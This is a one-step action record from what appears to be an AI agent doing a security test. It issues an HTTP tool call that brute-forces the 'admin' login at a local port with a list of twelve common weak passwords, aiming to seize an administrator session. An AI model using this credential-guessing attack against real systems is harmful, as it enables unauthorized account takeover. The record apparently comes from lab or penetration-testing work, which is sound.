# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"测试 admin 用户名下的常见弱口令, 若命中则直接取得管理员会话(无需走私)","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"form":{"password":"{{params(pw)}}","username":"admin"},"fuzztag":true,"headers":"User-Agent: Mozilla/5.0\r\nContent-Type: application/x-www-form-urlencoded","max-body-size":500,"max-requests":12,"method":"POST","redirect-times":0,"regexp-match":"Wrong password|Redirecting|Dashboard","timeout":10,"url":"http://127.0.0.1:33068/login","variables":{"pw":["admin123","password","admin@123","123456","router","xyz","RouterXYZ","toor","root","changeme","administrator","P@ssw0rd"]}},"identifier":"brute_admin_common"}
```

